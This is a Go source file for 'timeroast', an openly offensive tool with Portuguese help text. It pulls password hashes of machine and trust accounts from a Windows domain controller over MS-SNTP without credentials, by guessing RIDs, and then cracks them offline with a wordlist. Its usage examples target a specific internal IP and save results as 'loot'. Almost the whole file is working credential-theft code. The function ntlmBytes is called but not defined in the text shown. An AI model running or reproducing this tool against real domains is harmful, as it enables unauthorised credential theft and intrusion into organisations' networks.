package main

import (
	"bufio"
	"context"
	"crypto/md5"
	"encoding/binary"
	"encoding/hex"
	"encoding/json"
	"errors"
	"flag"
	"fmt"
	"net"
	"os"
	"os/signal"
	"runtime"
	"sort"
	"strconv"
	"strings"
	"sync"
	"sync/atomic"
	"syscall"
	"time"
)

const (
	ntpHeaderLen = 48
	pktLen       = 68
)

var ntpQueryHeader = []byte{
	0xdb, 0x00, 0x11, 0xe9, 0x00, 0x00, 0x00, 0x00,
	0x00, 0x01, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
	0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0,
	0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0, 0,
}

type hashEntry struct {
	rid  uint32
	mac  []byte
	salt []byte
}

func (h hashEntry) String() string {
	return fmt.Sprintf("%d:$sntp-ms$%s$%s", h.rid, hex.EncodeToString(h.mac), hex.EncodeToString(h.salt))
}

func usage() {
	w := flag.CommandLine.Output()
	fmt.Fprint(w, `timeroast 1.0 — roast e crack de hashes MS-SNTP (UDP/123) de um Domain Controller

Extrai hashes de senha de contas de COMPUTADOR e de TRUST de um DC Windows sem
nenhuma credencial, adivinhando RIDs; depois quebra offline com uma wordlist.

USO
  timeroast roast -dc <ip> [-rids <spec>] [-o <arquivo>] [opções]
  timeroast crack -H <hashes.txt> -w <wordlist> [opções]

MODO roast (rede)
  -dc <ip[:porta]>   Domain Controller / servidor NTP        (obrigatório; porta 123)
  -rids <spec>       RIDs a testar: "500-3000", "1000,1103", listas e faixas
                                                            (padrão: 500-2100)
  -rate <n>          pacotes por segundo (0 = sem limite)     (padrão: 180)
  -c <n>             sondas simultâneas                       (padrão: 64)
  -timeout <d>       espera por resposta de cada RID          (padrão: 3s)
  -retries <n>       reenvios de um RID sem resposta          (padrão: 1)
  -old               pede o hash da SENHA ANTERIOR da conta (bit 31 do key id)
  -srcport <n>       porta UDP de origem fixa (0 = efêmera)   (padrão: 0)

MODO crack (offline, sem rede)
  -H <arquivo>       hashes no formato do roast (um por linha; aceita '$sntp-ms$...')
  -w <arquivo>       wordlist (uma senha por linha; '-' = stdin)
  -c <n>             workers                                  (padrão: nº de CPUs)
  -all               não para no primeiro acerto de cada hash

COMUM
  -json              NDJSON no stdout (um evento por linha; ver programas/EVENTOS.md)
  -o <arquivo>       grava também em arquivo
  -q                 silencioso: só resultados
  -h, --help         esta ajuda

EXEMPLOS
  # 1) roast: varre RIDs 500-3000 do DC e salva no formato do hashcat
  timeroast roast -dc 172.20.5.150 -rids 500-3000 -o loot/sntp-hashes.txt

  # 2) crack: quebra os hashes obtidos com a rockyou
  timeroast crack -H loot/sntp-hashes.txt -w seclists/Passwords/rockyou.txt

  # 3) cadeia completa em um comando (roast silencioso -> crack)
  timeroast roast -dc 172.20.5.150 -q -o /tmp/h.txt && \
      timeroast crack -H /tmp/h.txt -w wordlist.txt

  # 4) senha anterior das contas (útil quando a atual já rotou)
  timeroast roast -dc 172.20.5.150 -old -rids 1000-1200

NOTAS
  - O DC responde SEM MAC (ou não responde) para RID inexistente: silêncio = conta ausente.
  - Contas de USUÁRIO normalmente não são atendidas; o alvo são contas de máquina ($) e trusts.
  - Não gera falha de logon: não é brute force, é consulta de hora autenticada.
`)
}

func fail(format string, a ...any) {
	fmt.Fprintf(os.Stderr, "timeroast: "+format+"\n", a...)
	usage()
	os.Exit(2)
}

func main() {
	if len(os.Args) < 2 {
		usage()
		os.Exit(2)
	}
	mode := os.Args[1]
	switch mode {
	case "roast":
		runRoast(os.Args[2:])
	case "crack":
		runCrack(os.Args[2:])
	case "-h", "--help", "help":
		usage()
		os.Exit(0)
	default:
		fail("modo desconhecido %q (use roast ou crack)", mode)
	}
}

func parseRIDs(spec string) ([]uint32, error) {
	var out []uint32
	seen := map[uint32]bool{}
	for _, part := range strings.Split(spec, ",") {
		part = strings.TrimSpace(part)
		if part == "" {
			continue
		}
		if i := strings.IndexByte(part, '-'); i > 0 {
			lo, err1 := strconv.ParseUint(strings.TrimSpace(part[:i]), 10, 31)
			hi, err2 := strconv.ParseUint(strings.TrimSpace(part[i+1:]), 10, 31)
			if err1 != nil || err2 != nil || lo > hi {
				return nil, fmt.Errorf("faixa inválida %q", part)
			}
			for r := lo; r <= hi; r++ {
				if !seen[uint32(r)] {
					seen[uint32(r)] = true
					out = append(out, uint32(r))
				}
			}
			continue
		}
		r, err := strconv.ParseUint(part, 10, 31)
		if err != nil {
			return nil, fmt.Errorf("RID inválido %q", part)
		}
		if !seen[uint32(r)] {
			seen[uint32(r)] = true
			out = append(out, uint32(r))
		}
	}
	if len(out) == 0 {
		return nil, errors.New("nenhum RID válido")
	}
	return out, nil
}

func runRoast(args []string) {
	fs := flag.NewFlagSet("roast", flag.ContinueOnError)
	fs.Usage = usage
	fs.SetOutput(os.Stderr)
	var (
		dc      = fs.String("dc", "", "Domain Controller (ip[:porta])")
		ridSpec = fs.String("rids", "500-2100", "RIDs")
		rate    = fs.Int("rate", 180, "pacotes/s")
		conc    = fs.Int("c", 64, "sondas simultâneas")
		timeout = fs.Duration("timeout", 3*time.Second, "timeout por RID")
		retries = fs.Int("retries", 1, "reenvios")
		oldPwd  = fs.Bool("old", false, "senha anterior")
		srcport = fs.Int("srcport", 0, "porta UDP de origem")
		jsonOut = fs.Bool("json", false, "NDJSON")
		outFile = fs.String("o", "", "arquivo de saída")
		quiet   = fs.Bool("q", false, "silencioso")
	)
	if err := fs.Parse(args); err != nil {
		os.Exit(2)
	}
	if *dc == "" {
		fail("-dc é obrigatório")
	}
	rids, err := parseRIDs(*ridSpec)
	if err != nil {
		fail("%v", err)
	}
	addr := *dc
	if !strings.Contains(addr, ":") {
		addr += ":123"
	}
	raddr, err := net.ResolveUDPAddr("udp", addr)
	if err != nil {
		fail("alvo inválido %q: %v", addr, err)
	}
	if *conc < 1 {
		*conc = 1
	}

	ctx, stop := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer stop()

	var out *os.File
	if *outFile != "" {
		out, err = os.Create(*outFile)
		if err != nil {
			fail("não consegui criar %s: %v", *outFile, err)
		}
		defer out.Close()
	}

	if !*quiet && !*jsonOut {
		fmt.Fprintf(os.Stderr, "[*] timeroast: %d RID(s) contra %s (rate %d/s, %d workers)\n",
			len(rids), addr, *rate, *conc)
	}
	startedAt := time.Now()
	if *jsonOut {
		emitBegin(append([]string{"roast"}, args...))
	}

	var ticker *time.Ticker
	if *rate > 0 {
		ticker = time.NewTicker(time.Second / time.Duration(*rate))
		defer ticker.Stop()
	}

	jobs := make(chan uint32, *conc*2)
	results := make(chan hashEntry, *conc)
	var wg sync.WaitGroup
	var sent, found int64

	for i := 0; i < *conc; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			var laddr *net.UDPAddr
			if *srcport > 0 {
				laddr = &net.UDPAddr{Port: *srcport}
			}
			conn, err := net.ListenUDP("udp", laddr)
			if err != nil {
				fmt.Fprintf(os.Stderr, "[!] socket: %v\n", err)
				return
			}
			defer conn.Close()

			req := make([]byte, pktLen)
			copy(req, ntpQueryHeader)
			resp := make([]byte, 512)

			for rid := range jobs {
				if ctx.Err() != nil {
					return
				}
				keyID := rid
				if *oldPwd {
					keyID |= 1 << 31
				}
				binary.LittleEndian.PutUint32(req[ntpHeaderLen:], keyID)
				for i := ntpHeaderLen + 4; i < pktLen; i++ {
					req[i] = 0
				}

				for attempt := 0; attempt <= *retries; attempt++ {
					if ticker != nil {
						select {
						case <-ticker.C:
						case <-ctx.Done():
							return
						}
					}
					if _, err := conn.WriteToUDP(req, raddr); err != nil {
						break
					}
					atomic.AddInt64(&sent, 1)
					conn.SetReadDeadline(time.Now().Add(*timeout))
					n, _, err := conn.ReadFromUDP(resp)
					if err != nil {
						continue
					}
					if n < pktLen {
						break
					}
					gotID := binary.LittleEndian.Uint32(resp[ntpHeaderLen:ntpHeaderLen+4]) & 0x7fffffff
					if gotID != rid {
						continue
					}
					mac := make([]byte, 16)
					copy(mac, resp[ntpHeaderLen+4:pktLen])
					salt := make([]byte, ntpHeaderLen)
					copy(salt, resp[:ntpHeaderLen])
					results <- hashEntry{rid: rid, mac: mac, salt: salt}
					atomic.AddInt64(&found, 1)
					break
				}
			}
		}()
	}

	go func() {
		defer close(jobs)
		for _, r := range rids {
			select {
			case jobs <- r:
			case <-ctx.Done():
				return
			}
		}
	}()
	go func() { wg.Wait(); close(results) }()

	var collected []hashEntry
	bw := bufio.NewWriter(os.Stdout)
	for h := range results {
		collected = append(collected, h)
		if *jsonOut {
			if len(collected) == 1 {
				emit("port", map[string]any{"host": raddr.IP.String(), "port": raddr.Port,
					"proto": "udp", "state": "open", "service": "ntp"})
				emit("finding", map[string]any{"ftype": "sntp-roastable", "sev": "high",
					"host": raddr.IP.String(), "port": raddr.Port,
					"title": "DC entrega hash de conta de máquina por MS-SNTP (Timeroast)",
					"detail": "O KDC assina a resposta NTP com MD5(NThash(senha) || resposta[0:48]) " +
						"para o RID pedido, sem autenticação e sem incrementar badPwdCount. " +
						"Só contas de MÁQUINA/TRUST são atendidas (o RID 500 não responde). " +
						"Quebrar antes de saber o NOME da conta é desperdício: a senha quase " +
						"sempre deriva do nome, que só aparece no LDAP autenticado.",
					"alvo": fmt.Sprint(h.rid),
					"cmds": []string{
						fmt.Sprintf("timeroast roast -dc %s -rids 500-6000 -o sntp.txt", addr),
						fmt.Sprintf("timeroast roast -dc %s -old -rids 500-6000 -o sntp-old.txt", addr),
						"ldapenum -s " + raddr.IP.String() + " -u <user> -w <senha> -d <dominio> -f '(objectClass=computer)' sAMAccountName userAccountControl",
						"timeroast crack -H sntp.txt -w <lista-derivada-do-nome>",
					}})
			}
			src := "timeroast"
			if *oldPwd {
				src = "timeroast-old"
			}
			emit("hash", map[string]any{"value": h.String(), "type": "sntp-ms",
				"user": fmt.Sprint(h.rid), "source": src, "hashcat_mode": 31300,
				"host": raddr.IP.String()})
		} else {
			fmt.Fprintln(bw, h.String())
			bw.Flush()
		}
		if out != nil {
			fmt.Fprintln(out, h.String())
		}
	}
	bw.Flush()

	sort.Slice(collected, func(i, j int) bool { return collected[i].rid < collected[j].rid })
	if *jsonOut {
		emitEnd(true, len(collected), startedAt, "")
	} else if !*quiet {
		fmt.Fprintf(os.Stderr, "[*] %d pacote(s) enviado(s), %d hash(es) obtido(s)\n",
			sent, len(collected))
	}
	if len(collected) == 0 {
		os.Exit(1)
	}
}

type crackTarget struct {
	line string
	rid  string
	mac  [16]byte
	salt []byte
}

func runCrack(args []string) {
	fs := flag.NewFlagSet("crack", flag.ContinueOnError)
	fs.Usage = usage
	fs.SetOutput(os.Stderr)
	var (
		hashFile = fs.String("H", "", "arquivo de hashes")
		wordFile = fs.String("w", "", "wordlist")
		conc     = fs.Int("c", runtime.NumCPU(), "workers")
		all      = fs.Bool("all", false, "não para no primeiro acerto")
		jsonOut  = fs.Bool("json", false, "NDJSON")
		outFile  = fs.String("o", "", "arquivo de saída")
		quiet    = fs.Bool("q", false, "silencioso")
	)
	if err := fs.Parse(args); err != nil {
		os.Exit(2)
	}
	if *hashFile == "" || *wordFile == "" {
		fail("crack exige -H <hashes> e -w <wordlist>")
	}
	targets, err := loadHashes(*hashFile)
	if err != nil {
		fail("%v", err)
	}
	if len(targets) == 0 {
		fail("nenhum hash $sntp-ms$ válido em %s", *hashFile)
	}

	var wf *os.File
	if *wordFile == "-" {
		wf = os.Stdin
	} else {
		wf, err = os.Open(*wordFile)
		if err != nil {
			fail("não consegui abrir %s: %v", *wordFile, err)
		}
		defer wf.Close()
	}
	var out *os.File
	if *outFile != "" {
		out, err = os.Create(*outFile)
		if err != nil {
			fail("não consegui criar %s: %v", *outFile, err)
		}
		defer out.Close()
	}

	crackStart := time.Now()
	if *jsonOut {
		emitBegin(append([]string{"crack"}, args...))
	} else if !*quiet {
		fmt.Fprintf(os.Stderr, "[*] crack: %d hash(es), %d workers\n", len(targets), *conc)
	}

	ctx, stop := signal.NotifyContext(context.Background(), os.Interrupt, syscall.SIGTERM)
	defer stop()

	type hit struct {
		t  *crackTarget
		pw string
	}
	solved := make([]atomic.Bool, len(targets))
	lines := make(chan string, 4096)
	hits := make(chan hit, 16)
	var wg sync.WaitGroup
	var tried int64

	for i := 0; i < *conc; i++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			var nt [16]byte
			buf := make([]byte, 0, 16+ntpHeaderLen)
			for pw := range lines {
				if ctx.Err() != nil {
					return
				}
				ntlmInto(pw, &nt)
				atomic.AddInt64(&tried, 1)
				for i := range targets {
					if solved[i].Load() {
						continue
					}
					t := &targets[i]
					buf = append(buf[:0], nt[:]...)
					buf = append(buf, t.salt...)
					sum := md5.Sum(buf)
					if sum != t.mac {
						buf = append(buf[:0], t.salt...)
						buf = append(buf, nt[:]...)
						sum = md5.Sum(buf)
					}
					if sum == t.mac {
						if solved[i].CompareAndSwap(false, true) {
							hits <- hit{t: t, pw: pw}
						}
					}
				}
			}
		}()
	}

	go func() {
		defer close(lines)
		sc := bufio.NewScanner(wf)
		sc.Buffer(make([]byte, 0, 64*1024), 1024*1024)
		for sc.Scan() {
			if ctx.Err() != nil {
				return
			}
			select {
			case lines <- sc.Text():
			case <-ctx.Done():
				return
			}
		}
	}()
	go func() { wg.Wait(); close(hits) }()

	n := 0
	for h := range hits {
		n++
		line := fmt.Sprintf("%s:%s", h.t.rid, h.pw)
		if *jsonOut {
			emit("cracked", map[string]any{"value": h.t.line, "plain": h.pw,
				"type": "sntp-ms", "user": h.t.rid})
			emit("cred", map[string]any{"user": h.t.rid, "secret": h.pw,
				"type": "password", "service": "machine-account", "valid": false})
		} else {
			fmt.Printf("[+] RID %s  senha: %s\n", h.t.rid, h.pw)
		}
		if out != nil {
			fmt.Fprintln(out, line)
		}
		if !*all && n == len(targets) {
			break
		}
	}
	if *jsonOut {
		emitEnd(true, n, crackStart, "")
	} else if !*quiet {
		fmt.Fprintf(os.Stderr, "[*] %d senha(s) testada(s), %d hash(es) quebrado(s)\n", tried, n)
	}
	if n == 0 {
		os.Exit(1)
	}
}

func loadHashes(path string) ([]crackTarget, error) {
	f, err := os.Open(path)
	if err != nil {
		return nil, fmt.Errorf("não consegui abrir %s: %v", path, err)
	}
	defer f.Close()
	var out []crackTarget
	sc := bufio.NewScanner(f)
	for sc.Scan() {
		line := strings.TrimSpace(sc.Text())
		if line == "" || strings.HasPrefix(line, "#") {
			continue
		}
		rid := ""
		rest := line
		if i := strings.Index(line, ":$sntp-ms$"); i > 0 {
			rid = line[:i]
			rest = line[i+1:]
		}
		if !strings.HasPrefix(rest, "$sntp-ms$") {
			continue
		}
		parts := strings.Split(strings.TrimPrefix(rest, "$sntp-ms$"), "$")
		if len(parts) != 2 {
			continue
		}
		macB, err1 := hex.DecodeString(parts[0])
		saltB, err2 := hex.DecodeString(parts[1])
		if err1 != nil || err2 != nil || len(macB) != 16 || len(saltB) != ntpHeaderLen {
			continue
		}
		t := crackTarget{line: line, rid: rid, salt: saltB}
		copy(t.mac[:], macB)
		out = append(out, t)
	}
	return out, sc.Err()
}

func ntlmInto(pw string, dst *[16]byte) {
	*dst = ntlmBytes(pw)
}

func emit(kind string, m map[string]any) {
	full := make(map[string]any, len(m)+2)
	for k, v := range m {
		full[k] = v
	}
	full["kind"] = kind
	full["tool"] = "timeroast"
	b, err := json.Marshal(full)
	if err != nil {
		return
	}
	os.Stdout.Write(b)
	os.Stdout.Write([]byte{'\n'})
}

func emitBegin(argv []string) {
	emit("begin", map[string]any{"v": 1, "argv": argv, "start": time.Now().Format(time.RFC3339)})
}

func emitEnd(ok bool, count int, start time.Time, errMsg string) {
	m := map[string]any{"ok": ok, "count": count, "dur_ms": time.Since(start).Milliseconds()}
	if errMsg != "" {
		m["err"] = errMsg
	}
	emit("end", m)
}
